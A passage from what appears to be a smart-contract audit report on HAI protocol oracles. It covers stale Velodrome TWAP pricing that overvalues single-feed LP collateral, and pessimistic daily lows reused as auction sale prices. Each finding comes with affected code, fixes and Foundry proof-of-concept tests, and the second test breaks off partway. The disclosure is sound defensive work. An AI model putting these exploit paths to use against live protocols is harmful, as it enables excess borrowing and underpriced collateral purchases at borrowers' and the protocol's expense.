The `getTwapPrice()` function at lines 323-351 samples the last `points` Velodrome observation intervals. For each interval between consecutive stored observations, it computes time-weighted average reserves as `(nextObservation.reserveCumulative - currentObservation.reserveCumulative) / timeElapsed` and derives a marginal output price from those average reserves. The function then averages these marginal prices across intervals.

Velodrome pools store cumulative reserve values at observation timestamps. When a pool has normal trading activity, observations are appended at regular intervals and `getTwapPrice()` samples recent reserve ratios. However, when a pool experiences a period of inactivity followed by a material price move, the newest stored observation can have a recent timestamp while the interval between that observation and the prior one spans the entire inactive period. The cumulative delta over that long interval still reflects the old reserve ratio. Because `getTwapPrice()` includes no maximum age check for the oldest observation, no expected interval-length validation, and no divergence check against current reserves, it can return a TWAP price that is temporally misaligned with the fresh Chainlink anchor.

When `getChainlinkPrice()` at lines 272-313 returns a valid, recent USD price for the anchored token and `getTwapPrice()` returns a stale-weighted ratio for the unanchored token, `getTokenPrices()` produces a derived USD price for the unanchored token that does not reflect its current market value. The `_getFairReservesPricing()` function consumes both token prices to compute the LP token value, and because one price is artificially inflated, the LP value is correspondingly overstated.

The pessimistic daily-low mechanism does not inherently prevent this overvaluation. The `_updatePrice()` function at lines 390-407 records the lowest price observed when an approved operator calls `updatePrice()`. If the operator samples during the window when the TWAP ratio is stale but the Chainlink anchor is fresh, the recorded daily low captures the already-inflated value. The `_getAdjustedPrice()` function at lines 410-433 then returns that sampled low across the two-day or three-day lookback window until a lower sample is recorded or the window expires.

### Impact Explanation
Single-feed LP collateral can be materially overvalued after relative price moves in the unanchored token when Velodrome observation intervals remain stale-weighted. Borrowers can mint excess debt against collateral whose true market value is lower than the oracle reports, creating protocol bad debt if the position is not liquidated before the collateral factor absorbs the discrepancy. Liquidations can be delayed because positions that should be unsafe appear healthy under the lagging derived price. When an approved operator samples prices during this state, the pessimistic daily-low path stores the inflated value and extends the overvaluation window across the multi-day lookback period.

### Likelihood Explanation
Single-feed deployments are explicitly supported by the oracle design and the vulnerable code path is live. The decisive observation state can occur through normal Velodrome market activity without requiring Chainlink compromise, oracle manipulation, or privileged access. Exploitation requires a deployed single-feed collateral, a material relative move in the unfed token, and stale-weighted Velodrome observation intervals combined with a borrowing window before fresher observations and operator samples reflect the new market price.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:272-313](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L272-L313)

</summary>

```solidity
  function getChainlinkPrice(uint256 _tokenIndex) public view returns (uint256 currentPrice) {
    address feedAddress;
    uint256 heartbeat;
    if (_tokenIndex == 0) {
      feedAddress = token0Feed;
      heartbeat = token0Heartbeat;
    } else {
      feedAddress = token1Feed;
      heartbeat = token1Heartbeat;
    }

    // pull latest data
    (, int256 price,, uint256 updatedAt,) = IChainlinkOracle(feedAddress).latestRoundData();

    // if a price is older than our preset heartbeat, we're in trouble
    if (block.timestamp - updatedAt > heartbeat) {
      revert PriceStale();
    }

    // you mean we can't have negative prices?
    if (price <= 0) {
      revert PriceInvalid();
    }

    // make sure the sequencer is up
    // uint80 roundID int256 sequencerAnswer, uint256 startedAt, uint256 updatedAt, uint80 answeredInRound
    (, int256 sequencerAnswer, uint256 startedAt,,) = sequencerUptimeFeed.latestRoundData();

    // Answer == 0: L2 Sequencer is up
    // Answer == 1: L2 Sequencer is down
    if (sequencerAnswer == 1) {
      revert SequencerDown();
    }

    // Make sure a grace period of one hour has passed after the sequencer is back up.
    uint256 timeSinceUp = block.timestamp - startedAt;
    if (timeSinceUp < 3600) {
      revert GracePeriodNotOver();
    }

    currentPrice = uint256(price);
  }
```
</details>

  - `getChainlinkPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:323-364](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L323-L364)

</summary>

```solidity
  function getTwapPrice(address _token, uint256 _tokenAmount) public view returns (uint256 twapPrice) {
    IVeloPool poolContract = IVeloPool(pool);

    uint256 length = poolContract.observationLength() - 1;
    uint256 i = length - points;

    for (; i < length;) {
      IVeloPool.Observation memory nextObservation = poolContract.observations(i + 1);
      IVeloPool.Observation memory currentObservation = poolContract.observations(i);
      uint256 timeElapsed = nextObservation.timestamp - currentObservation.timestamp;
      uint256 reserve0Average =
        (nextObservation.reserve0Cumulative - currentObservation.reserve0Cumulative) / timeElapsed;
      uint256 reserve1Average =
        (nextObservation.reserve1Cumulative - currentObservation.reserve1Cumulative) / timeElapsed;

      twapPrice += _getMarginalAmountOut(_token, _tokenAmount, reserve0Average, reserve1Average);

      unchecked {
        i++;
      }
    }

    twapPrice /= points;
  }

  // by default we use 0.01 tokens in this function to more accurately price small pools
  function getTokenPrices() public view returns (uint256 price0, uint256 price1) {
    // check if we have chainlink feeds or TWAP for each token
    if (token0Feed != address(0)) {
      price0 = getChainlinkPrice(0); // returned with 8 decimals
      if (token1Feed != address(0)) {
        price1 = getChainlinkPrice(1); // returned with 8 decimals
      } else {
        // get twap price for token1. this is the amount of token1 we would get from 0.01 token0
        price1 = (price0 * decimals1) / (getTwapPrice(token0, decimals0 / 100) * 100);
      }
    } else if (token1Feed != address(0)) {
      price1 = getChainlinkPrice(1); // returned with 8 decimals
      // get twap price for token0. this is the amount of token0 we would get from 0.01 token1
      price0 = (price1 * decimals0) / (getTwapPrice(token1, decimals1 / 100) * 100);
    }
  }
```
</details>

  - `getTwapPrice()`
  - `getTokenPrices()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:380-433](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L380-L433)

</summary>

```solidity
  function _updatePrice() internal {
    // get current fair reserves pricing
    uint256 currentPrice = _getFairReservesPricing(pool);

    // increment our counter whether we store the price or not
    uint256 day = currentDay();
    dailyUpdates[day] += 1;

    // store price if it's today's low
    uint256 todaysLow = dailyLow[day];
    if (todaysLow == 0 || currentPrice < todaysLow) {
      dailyLow[day] = currentPrice;
      emit RecordDailyLow(currentPrice);
    }
  }

  /* ========== HELPER VIEW FUNCTIONS ========== */

  // since this is called on every check for pricing, a potential liquidator could manipulate the price downward to liquidate a user

  // adjust our reported pool price as needed for 48-hour lows and hard upper/lower limits
  function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
    // start off with our standard price
    uint256 day = currentDay();

    // if we haven't updated yet today, pretend it's yesterday instead
    if (dailyUpdates[day] == 0) {
      day -= 1;
      if (dailyUpdates[day] == 0) {
        revert NoRecentPriceUpdates();
      }
    }

    // get today's low
    uint256 todaysLow = dailyLow[day];

    // get yesterday's low
    uint256 yesterdaysLow = dailyLow[day - 1];

    // calculate price based on two-day low
    adjustedPrice = todaysLow > yesterdaysLow && yesterdaysLow > 0 ? yesterdaysLow : todaysLow;

    // if using three-day low, compare again
    if (useThreeDayLow) {
      uint256 dayBeforeYesterdaysLow = dailyLow[day - 2];
      adjustedPrice =
        adjustedPrice > dayBeforeYesterdaysLow && dayBeforeYesterdaysLow > 0 ? dayBeforeYesterdaysLow : adjustedPrice;
    }
  }

  // calculate price based on fair reserves, not spot reserves
  function _getFairReservesPricing(address _pool) internal view returns (uint256 fairReservesPricing) {
    // get what we need to calculate our reserves and pricing
    IVeloPool poolContract = IVeloPool(_pool);
```
</details>

  - `_updatePrice()`
  - `_getAdjustedPrice()`
  - `_getFairReservesPricing()`

<details>
<summary>

[src/interfaces/external/IVeloPool.sol:7-32](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/interfaces/external/IVeloPool.sol#L7-L32)

</summary>

```solidity
  struct Observation {
    uint256 timestamp;
    uint256 reserve0Cumulative;
    uint256 reserve1Cumulative;
  }

  /**
   * @notice Returns the value of tokens in existence.
   */
  function totalSupply() external view returns (uint256 _totalSupply);
  /**
   * @notice Amount of token0 in pool
   */
  function reserve0() external view returns (uint256 _reserve0);
  /**
   * @notice Amount of token1 in pool
   */
  function reserve1() external view returns (uint256 _reserve1);

  function symbol() external view returns (string memory _symbol);

  function quote(address tokenIn, uint256 amountIn, uint256 granularity) external view returns (uint256);

  function observationLength() external view returns (uint256);

  function observations(uint256 index) external view returns (Observation memory);
```
</details>

  - `Observation` struct
  - `observationLength()`
  - `observations()`

### Recommendation
For collateral-bearing deployments, require independent Chainlink feeds for both pool tokens where possible. If one-feed mode must remain supported, add explicit safety controls to fail closed when the synthetic derived price is temporally inconsistent:

- Enforce a maximum age for the oldest observation used in `getTwapPrice()` by checking that `currentObservation.timestamp` for the first interval is within an acceptable window of the current block timestamp.
- Validate that the intervals between consecutive observations approximate the expected observation cadence; reject TWAP computations when any single interval spans a duration significantly longer than the typical update frequency.
- Consider adding a divergence check that compares the TWAP-derived ratio to the current pool reserve ratio and rejects prices when the discrepancy exceeds a configured threshold.
- Apply conservative collateral factors or liquidation haircuts for single-feed pools to absorb short-term mispricing windows.
- Require sufficiently frequent operator updates before pessimistic prices are considered valid, ensuring that daily-low samples reflect recent market conditions rather than stale states.

These controls prevent the oracle from combining a fresh Chainlink anchor with stale Velodrome observation intervals, reducing the risk that materially invalid derived prices inflate borrow power for single-feed collateral.

### Proof-of-Concept
<details>
<summary>`test/poc/StaleVelodromeTwapPoC.t.sol`:</summary>

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.8.20;

import {PessimisticVeloSingleOracle} from '@contracts/oracles/PessimisticVeloSingleOracle.sol';
import {IVeloPool} from '@interfaces/external/IVeloPool.sol';
import {MockVeloPool, PoCBase} from './PoC.t.sol';

/// @notice Small extension of the provided PoC mock so the current pool reserves can move
/// after the last stored Velodrome observation, matching how a real pool can trade before
/// a fresh observation covering the new ratio is available to the oracle.
contract MutableMockVeloPool is MockVeloPool {
  constructor(address t0, address t1, bool stable_, uint256 dec0, uint256 dec1)
    MockVeloPool(t0, t1, stable_, dec0, dec1)
  {}

  function setReserves(uint256 _reserve0, uint256 _reserve1) external {
    reserve0 = _reserve0;
    reserve1 = _reserve1;
  }
}

contract StaleVelodromeTwapPoC is PoCBase {
  function test_staleVelodromeTwapOvervaluesOneFeedLpCollateral() public {
    // Current time is far after the mocked observation window. Chainlink remains fresh.
    vm.warp(60 days);
    _mockSequencerUp();

    // USDC has a Chainlink feed; VELO is deliberately unfed and therefore priced from
    // Velodrome observations. This is a supported deployment mode of the oracle.
    MutableMockVeloPool mockPool = new MutableMockVeloPool(USDC, VELO, false, 1e6, 1e18);
    mockPool.setTotalSupply(1_000_000e18);

    // Old TWAP ratio: 1,000,000 USDC against 1,000,000 VELO, implying VELO = $1.
    // The pool has normal 30-minute observations, then no observation-updating activity
    // for almost 60 days. A first trade at the current timestamp can append a fresh
    // observation that still accrues the old reserves over the long idle interval before
    // the trade's new reserves are stored. This means newest-observation recency is fine,
    // but the sampled cadence/window is stale-weighted and unbounded.
    uint256 oldReserve0 = 1_000_000e6;
    uint256 oldReserve1 = 1_000_000e18;
    mockPool.pushObservation(0, 0, 0);
    mockPool.pushObservation(1800, oldReserve0 * 1800, oldReserve1 * 1800);
    mockPool.pushObservation(3600, oldReserve0 * 3600, oldReserve1 * 3600);
    mockPool.pushObservation(5400, oldReserve0 * 5400, oldReserve1 * 5400);
    mockPool.pushObservation(block.timestamp, oldReserve0 * block.timestamp, oldReserve1 * block.timestamp);

    IVeloPool.Observation memory newest = mockPool.observations(mockPool.observationLength() - 1);
    IVeloPool.Observation memory previous = mockPool.observations(mockPool.observationLength() - 2);
    assertEq(newest.timestamp, block.timestamp, 'precondition: newest observation is fresh');
    assertGt(newest.timestamp - previous.timestamp, 59 days, 'precondition: sampled observation cadence is stale');

    // The market-moving trade leaves current reserves showing VELO around $0.10,
    // represented by a volatile-pool reserve ratio of 300k USDC : 3m VELO.
    mockPool.setReserves(300_000e6, 3_000_000e18);

    PessimisticVeloSingleOracle vulnerableOracle =
      _deployOracle(address(mockPool), address(_newFeed(100_000_000)), address(0), POINTS);

    // A reference oracle with an independent fresh feed for the second token shows the
    // value the same LP reserves should have after the 90% VELO price drop.
    PessimisticVeloSingleOracle truthfulOracle =
      _deployOracle(address(mockPool), address(_newFeed(100_000_000)), address(_newFeed(10_000_000)), POINTS);

    (uint256 usdcPrice, uint256 staleVeloPrice) = vulnerableOracle.getTokenPrices();
    assertEq(usdcPrice, 100_000_000, 'fresh Chainlink USDC anchor');
    assertEq(staleVeloPrice, 100_000_000, 'unfed token is still priced from stale 1:1 TWAP');

    uint256 vulnerableLpPrice = vulnerableOracle.getCurrentPoolPrice(false);
    uint256 truthfulLpPrice = truthfulOracle.getCurrentPoolPrice(false);

    // Concrete impact: the collateral oracle overstates the same LP token by >3x.
    assertGt(vulnerableLpPrice, truthfulLpPrice * 3, 'stale one-feed oracle materially overvalues LP');

    // The pessimistic daily-low path does not fix this if the operator samples while the
    // Velodrome ratio is stale; it records the already-inflated price as today's low.
    vulnerableOracle.setOperator(address(this), true);
    vulnerableOracle.updatePrice();
    uint256 pessimisticPrice = vulnerableOracle.getCurrentPoolPrice(true);
    assertEq(pessimisticPrice, vulnerableLpPrice, 'pessimistic path stores the stale overvaluation');

    uint256 overstatedPoolValue = ((vulnerableLpPrice - truthfulLpPrice) * mockPool.totalSupply()) / 1e18;
    assertGt(overstatedPoolValue, 1_000_000e8, 'more than $1m of excess reported pool value');
  }
}
```
</details>

**Command:**

`forge test --match-path test/poc/StaleVelodromeTwapPoC.t.sol -vvv`

**Impact:**

The PoC passes and demonstrates that a one-feed PessimisticVeloSingleOracle can overvalue the same LP token by more than 3x when the unfed token price is derived from stale-weighted Velodrome TWAP observations. It also shows the pessimistic daily-low path records the inflated value when updatePrice() is called during this state, leaving getCurrentPoolPrice(true) overvalued as well.

<a id="h-03-pessimistic-velo-lows-are-reused-as-auction-sale-prices-after-recovery"></a>

## <span style="color:#f97316; font-weight:700;">H-03</span> Pessimistic Velo lows are reused as auction sale prices after recovery

Status: <span style="color:#6d28d9; font-weight:600; white-space:nowrap;">Acknowledged</span>

Severity: <span style="color:#f97316; font-weight:600;">High</span> ≈ Impact: <span style="color:#f97316; font-weight:600;">High</span> × Likelihood: <span style="color:#eab308; font-weight:600;">Medium</span>

### Summary
Collateral auctions for Velodrome LP and vault positions use the same pessimistic oracle configured for liquidation eligibility, causing seized collateral to be sold at stale two- or three-day lows even after the market has recovered. Bidders can purchase collateral at the historical low price and realize gains at the recovered market value, while borrowers lose excess collateral and the protocol under-recovers debt.

### Description
The `PessimisticVeloSingleOracle` maintains rolling daily lows and returns the minimum value from a two- or three-day window when `getCurrentPoolPrice(true)` is called. This conservative pricing approach reduces borrow power and may trigger liquidations based on recent lows rather than current market prices. The first-party `AbstractVeloVaultRelayer` at `src/contracts/oracles/AbstractVeloVaultRelayer.sol:41-85` hardcodes `veloLpOracle.getCurrentPoolPrice(true)` in its `getResultWithValidity()` method, exposing the pessimistic low as the oracle result consumed by both the `OracleRelayer` for safety checks and the `CollateralAuctionHouse` for auction execution.

When a SAFE is liquidated, the `CollateralAuctionHouse` starts an auction and later executes purchases through `buyCollateral()` at `src/contracts/CollateralAuctionHouse.sol:247-278`. The purchase flow calls `_getCollateralPrice()`, which reads `oracleRelayer().cParams(collateralType).oracle` directly and receives the same pessimistic value used for liquidation eligibility. The `_getBoughtCollateral()` function at `src/contracts/CollateralAuctionHouse.sol:104-132` then computes the amount of collateral transferred as `bid / discountedPrice`, where `discountedPrice` is derived from the stale multi-day low.

If an approved operator records a genuine price drop in `dailyLow` and the market subsequently recovers before the low ages out of the pessimistic window, the current fair price diverges from the oracle's reported value. SAFEs that would be healthy at the current market price become liquidatable under the stored pessimistic low. Once an auction exists, any bidder can call `buyCollateral()` and receive collateral priced at the stale low. The bidder pays the historical low value (after discount), receives the full amount of seized collateral, and can dispose of it near the recovered market price. The borrower receives no leftover collateral, and the protocol under-recovers the target debt amount relative to current-price execution.

### Impact Explanation
Auctions for affected Velodrome LP or vault collateral sell seized assets at stale two- or three-day lows even after market recovery. The proof-of-concept demonstrates collateral worth 1,000 coins at the recovered fair price being sold for 500 coins, leaving the borrower with no leftover collateral and causing 250 coins of avoidable under-recovery for a 750-coin debt. In production environments this creates unnecessary borrower losses, bidder windfalls, and protocol under-recovery during post-dip recovery windows, compounding the auction discount with the spread between the stale low and the current market value.

### Likelihood Explanation
Exploitation requires governance to configure the pessimistic relayer as the collateral oracle, an approved operator to record a genuine low, the market to recover before the low ages out, and a SAFE whose valuation differs materially between the stale low and current price. The underpriced purchase path is permissionless once an auction exists, and the first-party Velo vault relayer hardcodes the pessimistic pricing.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:391-438](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L391-L438)

</summary>

```solidity
      dailyLow[day] = currentPrice;
      emit RecordDailyLow(currentPrice);
    }
  }

  /* ========== HELPER VIEW FUNCTIONS ========== */

  // since this is called on every check for pricing, a potential liquidator could manipulate the price downward to liquidate a user

  // adjust our reported pool price as needed for 48-hour lows and hard upper/lower limits
  function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
    // start off with our standard price
    uint256 day = currentDay();

    // if we haven't updated yet today, pretend it's yesterday instead
    if (dailyUpdates[day] == 0) {
      day -= 1;
      if (dailyUpdates[day] == 0) {
        revert NoRecentPriceUpdates();
      }
    }

    // get today's low
    uint256 todaysLow = dailyLow[day];

    // get yesterday's low
    uint256 yesterdaysLow = dailyLow[day - 1];

    // calculate price based on two-day low
    adjustedPrice = todaysLow > yesterdaysLow && yesterdaysLow > 0 ? yesterdaysLow : todaysLow;

    // if using three-day low, compare again
    if (useThreeDayLow) {
      uint256 dayBeforeYesterdaysLow = dailyLow[day - 2];
      adjustedPrice =
        adjustedPrice > dayBeforeYesterdaysLow && dayBeforeYesterdaysLow > 0 ? dayBeforeYesterdaysLow : adjustedPrice;
    }
  }

  // calculate price based on fair reserves, not spot reserves
  function _getFairReservesPricing(address _pool) internal view returns (uint256 fairReservesPricing) {
    // get what we need to calculate our reserves and pricing
    IVeloPool poolContract = IVeloPool(_pool);
    (uint256 reserve0, uint256 reserve1,) = poolContract.getReserves();

    // make sure our reserves are normalized to 18 decimals (looking at you, USDC)
    reserve0 = (reserve0 * DECIMALS) / decimals0;
    reserve1 = (reserve1 * DECIMALS) / decimals1;
```
</details>

  - `_getAdjustedPrice()`, `dailyLow`, `useThreeDayLow`

<details>
<summary>

[src/contracts/oracles/AbstractVeloVaultRelayer.sol:41-85](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/AbstractVeloVaultRelayer.sol#L41-L85)

</summary>

```solidity
    if (address(_veloLpOracle) == address(0)) {
      revert AbstractVeloVaultRelayer_NullVeloLpOracle();
    }

    veloPool = _veloPool;
    veloLpOracle = _veloLpOracle;

    symbol = _symbol;
  }

  /// @inheritdoc IBaseOracle
  /// @notice This function always returns `_validity` as `true` since there are no conditions where the result would be invalid.
  function getResultWithValidity() external view returns (uint256 _result, bool _validity) {
    uint256 _totalValue = _getPriceValue();

    return (_totalValue, true);
  }
  /// @inheritdoc IBaseOracle

  function read() external view returns (uint256 _result) {
    return _getPriceValue();
  }

  function _getPriceValue() internal view returns (uint256 _combinedPriceValue) {
    // 1 yvToken or mooToken
    uint256 _baseTokenBalance = 1_000_000_000_000_000_000;

    // # of velo LP tokens in 1 yvToken
    uint256 _veloLpBalance = _baseTokenBalance.wmul(_getPricePerFullShare());

    // price of 1 velo LP token in chainlink price decimals (8)
    uint256 _veloLpPrice = veloLpOracle.getCurrentPoolPrice(true);

    uint256 _price = (_veloLpBalance * _veloLpPrice) / 1e8;

    if (_price == 0) {
      revert AbstractVeloVaultRelayer_ZeroPrice();
    }

    return _price;
  }

  /// @notice Virtual function to be implemented by child contracts
  function _getPricePerFullShare() internal view virtual returns (uint256 _pricePerFullShare);
}
```
</details>

  - `getResultWithValidity()`, `_getPriceValue()`

<details>
<summary>

[src/contracts/CollateralAuctionHouse.sol:104-155](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/CollateralAuctionHouse.sol#L104-L155), [src/contracts/CollateralAuctionHouse.sol:247-278](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/CollateralAuctionHouse.sol#L247-L278)

</summary>

```solidity
   * @notice Get the amount of bought collateral from a specific auction using collateral and system coin prices, with a custom discount
   * @param  _collateralPrice The collateral price fetched from the Oracle
   * @param  _systemCoinPrice The system coin redemption price fetched from the OracleRelayer
   * @param  _amountToSell The amount of collateral being auctioned
   * @param  _adjustedBid The limited system coin bid
   * @param  _customDiscount The discount offered
   * @return _boughtCollateral Amount of collateral bought for given parameters
   * @return _readjustedBid Amount of system coins actually used to buy the collateral
   * @dev    The inputted bid is capped to the amount of system coins needed to buy all collateral
   */
  function _getBoughtCollateral(
    uint256 _collateralPrice,
    uint256 _systemCoinPrice,
    uint256 _amountToSell,
    uint256 _adjustedBid,
    uint256 _customDiscount
  ) internal pure returns (uint256 _boughtCollateral, uint256 _readjustedBid) {
    // calculate the collateral price in relation to the latest system coin price and apply the discount
    uint256 _discountedPrice = _collateralPrice.wmul(_customDiscount).rdiv(_systemCoinPrice);
    // calculate the amount of collateral bought
    _boughtCollateral = _adjustedBid.wdiv(_discountedPrice);

    if (_boughtCollateral <= _amountToSell) {
      return (_boughtCollateral, _adjustedBid);
    } else {
      // if calculated collateral amount exceeds the amount for sale, adjust it to the remaining amount
      _readjustedBid = _adjustedBid * _amountToSell / _boughtCollateral;
      return (_amountToSell, _readjustedBid);
    }
  }

  /**
   * @notice Get the collateral price from the oracle
   * @return _collateralPrice The collateral price if valid [wad]
   */
  function _getCollateralPrice() internal view returns (uint256 _collateralPrice) {
    IBaseOracle _oracle = oracleRelayer().cParams(collateralType).oracle;
    bool _hasValidValue;
    (_collateralPrice, _hasValidValue) = _oracle.getResultWithValidity();
    if (!_hasValidValue) return 0;

    return _collateralPrice;
  }

  /**
   * @notice Get the upcoming discount that will be used in a specific auction
   * @param  _id The ID of the auction to calculate the upcoming discount for
   * @return _auctionDiscount The upcoming discount that will be used in the targeted auction
   */
  function _getAuctionDiscount(uint256 _id) internal view returns (uint256 _auctionDiscount) {
    uint256 _auctionTimestamp = _auctions[_id].initialTimestamp;
    if (_auctionTimestamp == 0) return WAD; // auction is finished, return no discount

... [lines 156-246 truncated]

    uint256 _id,
    uint256 _wad
  ) external whenEnabled returns (uint256 _boughtCollateral, uint256 _adjustedBid) {
    Auction storage _auction = _auctions[_id];
    if (_wad == 0 || _wad < _params.minimumBid) revert CAH_InvalidBid();

    // Bound max amount offered in exchange for collateral (in case someone offers more than it's necessary)
    _adjustedBid = _getAdjustedBid(_id, _wad);
    if (_adjustedBid == 0) revert CAH_InexistentAuction();

    // Read (and update) the redemption price
    uint256 _redemptionPrice = oracleRelayer().redemptionPrice();
    if (_redemptionPrice == 0) revert CAH_InvalidRedemptionPriceProvided();

    // Read and check the collateral price
    uint256 _collateralPrice = _getCollateralPrice();
    if (_collateralPrice == 0) revert CAH_CollateralOracleInvalidValue();

    // Get and check the amount of collateral bought
    (_boughtCollateral, _adjustedBid) = _getBoughtCollateral(
      _collateralPrice, _redemptionPrice, _auction.amountToSell, _adjustedBid, _getAuctionDiscount(_id)
    );
    if (_boughtCollateral == 0) revert CAH_NullBoughtAmount();

    // Transfer the bid to the income recipient
    safeEngine.transferInternalCoins({
      _source: msg.sender,
      _destination: _auction.auctionIncomeRecipient,
      _rad: _adjustedBid * RAY
    });

    if (_adjustedBid * RAY < _auction.amountToRaise && _auction.amountToSell > _boughtCollateral) {
```
</details>

  - `_getBoughtCollateral()`, `_getCollateralPrice()`, `buyCollateral()`

### Recommendation
Separate risk pricing from auction execution pricing. Retain the pessimistic low for SAFE safety and liquidation thresholds if conservative risk management is desired, but configure collateral auctions to use a current fair-reserve or vault-share price that maintains the same Chainlink freshness and sequencer validity checks. This can be achieved by introducing a separate auction oracle parameter in the `CollateralAuctionHouse` configuration or by adding a mode flag to the relayer that switches between pessimistic and current pricing contexts. If the current execution oracle becomes unavailable or invalid during an auction, block purchases rather than clearing collateral at a stale pessimistic low. Document the intended policy explicitly if governance chooses to retain pessimistic auction pricing, and adjust liquidation penalties and auction discounts to account for the compounded discount from stale lows plus auction discounts.

### Proof-of-Concept
<details>
<summary>`test/poc/SharedPessimisticAuctionPoC.t.sol`:</summary>

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.8.20;

import {PoCBase, MockChainlinkFeed, MockVeloPool} from './PoC.t.sol';

import {CollateralAuctionHouse, ICollateralAuctionHouse} from '@contracts/CollateralAuctionHouse.sol';
import {AbstractVeloVaultRelayer} from '@contracts/oracles/AbstractVeloVaultRelayer.sol';
import {IVeloPool} from '@interfaces/external/IVeloPool.sol';
import {IPessimisticVeloLpOracle} from '@interfaces/external/IPessimisticVeloLpOracle.sol';
import {IBaseOracle} from '@interfaces/oracles/IBaseOracle.sol';
import {IOracleRelayer} from '@interfaces/IOracleRelayer.sol';
import {RAY, WAD} from '@libraries/Math.sol';

/// @notice Concrete one-to-one vault relayer so the PoC uses the real AbstractVeloVaultRelayer pricing code.
contract OneToOneVeloVaultRelayer is AbstractVeloVaultRelayer {
  constructor(IVeloPool _veloPool, IPessimisticVeloLpOracle _veloLpOracle)
    AbstractVeloVaultRelayer(_veloPool, _veloLpOracle, 'yvVELO-LP / USD')
  {}

  function _getPricePerFullShare() internal pure override returns (uint256 _pricePerFullShare) {
    return WAD;
  }
}

contract MockSAFEEngineForAuction {
  mapping(bytes32 _cType => mapping(address _account => uint256 _wad)) public tokenCollateral;
  mapping(address _account => uint256 _rad) public coinBalance;

  function mintCollateral(bytes32 _cType, address _account, uint256 _wad) external {
    tokenCollateral[_cType][_account] += _wad;
  }

  function mintInternalCoins(address _account, uint256 _rad) external {
    coinBalance[_account] += _rad;
  }

  function transferCollateral(bytes32 _cType, address _source, address _destination, uint256 _wad) external {
    require(tokenCollateral[_cType][_source] >= _wad, 'insufficient collateral');
    tokenCollateral[_cType][_source] -= _wad;
    tokenCollateral[_cType][_destination] += _wad;
  }

  function transferInternalCoins(address _source, address _destination, uint256 _rad) external {
    require(coinBalance[_source] >= _rad, 'insufficient coins');
    coinBalance[_source] -= _rad;
    coinBalance[_destination] += _rad;
  }
}

contract MockLiquidationEngineForAuction {
  uint256 public removedCoinsFromAuction;

  function startAuction(
    CollateralAuctionHouse _auctionHouse,
    address _forgoneCollateralReceiver,
    address _auctionIncomeRecipient,
    uint256 _amountToRaise,
    uint256 _amountToSell
  ) external returns (uint256 _id) {
    return _auctionHouse.startAuction(_forgoneCollateralReceiver, _auctionIncomeRecipient, _amountToRaise, _amountToSell);
  }

  function removeCoinsFromAuction(uint256 _rad) external {
    removedCoinsFromAuction += _rad;
  }
}

contract MockOracleRelayerForAuction {
  IOracleRelayer.OracleRelayerCollateralParams internal _cParams;

  constructor(IBaseOracle _oracle) {
    _cParams = IOracleRelayer.OracleRelayerCollateralParams({
      oracle: _oracle,
      safetyCRatio: RAY,
      liquidationCRatio: RAY
    });
  }

  function cParams(bytes32) external view returns (IOracleRelayer.OracleRelayerCollateralParams memory _params) {
    return _cParams;
  }

  function calcRedemptionPrice() external pure returns (uint256 _redemptionPrice) {
    return RAY;
  }

  function redemptionPrice() external pure returns (uint256 _redemptionPrice) {
    return RAY;
  }
}

contract SharedPessimisticAuctionPoC is PoCBase {
  bytes32 internal constant CTYPE = bytes32('YV-VELO-LP');
  address internal constant VICTIM_SAFE = address(0xB0B);
  address internal constant INCOME_RECIPIENT = address(0xACc0);
  address internal constant BIDDER = address(0xB1D);
  uint256 internal constant COLLATERAL_TO_SELL = 10e18;
  uint256 internal constant DEBT_TO_RAISE = 750e18;

  function test_stalePessimisticLowIsUsedAsExecutableAuctionPriceAfterRecovery() public {
    // The SAFE is worth 1,000 coins after recovery, but only 500 coins at the recorded low.
    vm.warp(10 days);
    _mockSequencerUp();

    MockVeloPool pool = _newMockPool(address(0xAAA0), address(0xBBB0), false, 1e18, 1e18);
    pool.setConstantObservations(1000e18, 1000e18, POINTS + 1);
    pool.setTotalSupply(2000e18);

    MockChainlinkFeed feed0 = _newFeed(50e8);
    MockChainlinkFeed feed1 = _newFeed(50e8);
    IPessimisticVeloLpOracle veloLpOracle = IPessimisticVeloLpOracle(
      address(_deployOracle(address(pool), address(feed0), address(feed1), POINTS))
    );

    // A normal approved operator records the dip. The attacker does not need this permission.
    PessimisticVeloSingleOracleLike(address(veloLpOracle)).setOperator(address(this), true);
    PessimisticVeloSingleOracleLike(address(veloLpOracle)).updatePrice();

    // Market recovers before the low ages out.
    feed0.set(100e8, block.timestamp);
    feed1.set(100e8, block.timestamp);

    uint256 currentPrice8 = veloLpOracle.getCurrentPoolPrice(false);
    uint256 pessimisticPrice8 = veloLpOracle.getCurrentPoolPrice(true);
    assertEq(currentPrice8, 100e8);
    assertEq(pessimisticPrice8, 50e8);

    uint256 recoveredCollateralValue = (COLLATERAL_TO_SELL * currentPrice8) / 1e8;
    uint256 staleLowCollateralValue = (COLLATERAL_TO_SELL * pessimisticPrice8) / 1e8;
    assertGt(recoveredCollateralValue, DEBT_TO_RAISE, 'SAFE is healthy at the recovered current price');
    assertLt(staleLowCollateralValue, DEBT_TO_RAISE, 'SAFE is liquidatable only under the stale pessimistic low');

